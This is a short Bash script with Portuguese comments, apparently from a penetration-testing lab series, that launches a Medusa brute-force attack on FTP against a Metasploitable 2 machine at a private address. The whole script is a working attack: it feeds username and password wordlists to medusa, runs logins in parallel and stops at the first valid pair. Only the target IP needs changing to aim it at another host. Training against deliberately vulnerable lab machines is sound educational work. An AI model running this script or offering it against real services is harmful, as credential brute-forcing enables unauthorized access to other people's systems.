#!/usr/bin/env bash
# =============================================================
# Cenário 1 — Força bruta em FTP com Medusa
# Alvo: Metasploitable 2 (vsftpd 2.3.4) na porta 21
# =============================================================
# Uso: ./01_ftp_medusa.sh
# Ajuste ALVO para o IP do seu Metasploitable, se necessário.

ALVO="192.168.128.2"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] Iniciando ataque de força bruta em FTP contra $ALVO"
echo "[*] Usuários: $USUARIOS | Senhas: $SENHAS"
echo

# -h  host alvo
# -U  arquivo com lista de usuários
# -P  arquivo com lista de senhas
# -M  módulo do serviço (ftp)
# -t  nº de logins em paralelo (baixo, pois o alvo é emulado)
# -f  para no primeiro par usuário:senha válido por host
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M ftp -t 4 -f

echo
echo "[*] Fim. Procure pelas linhas marcadas com [SUCCESS]."
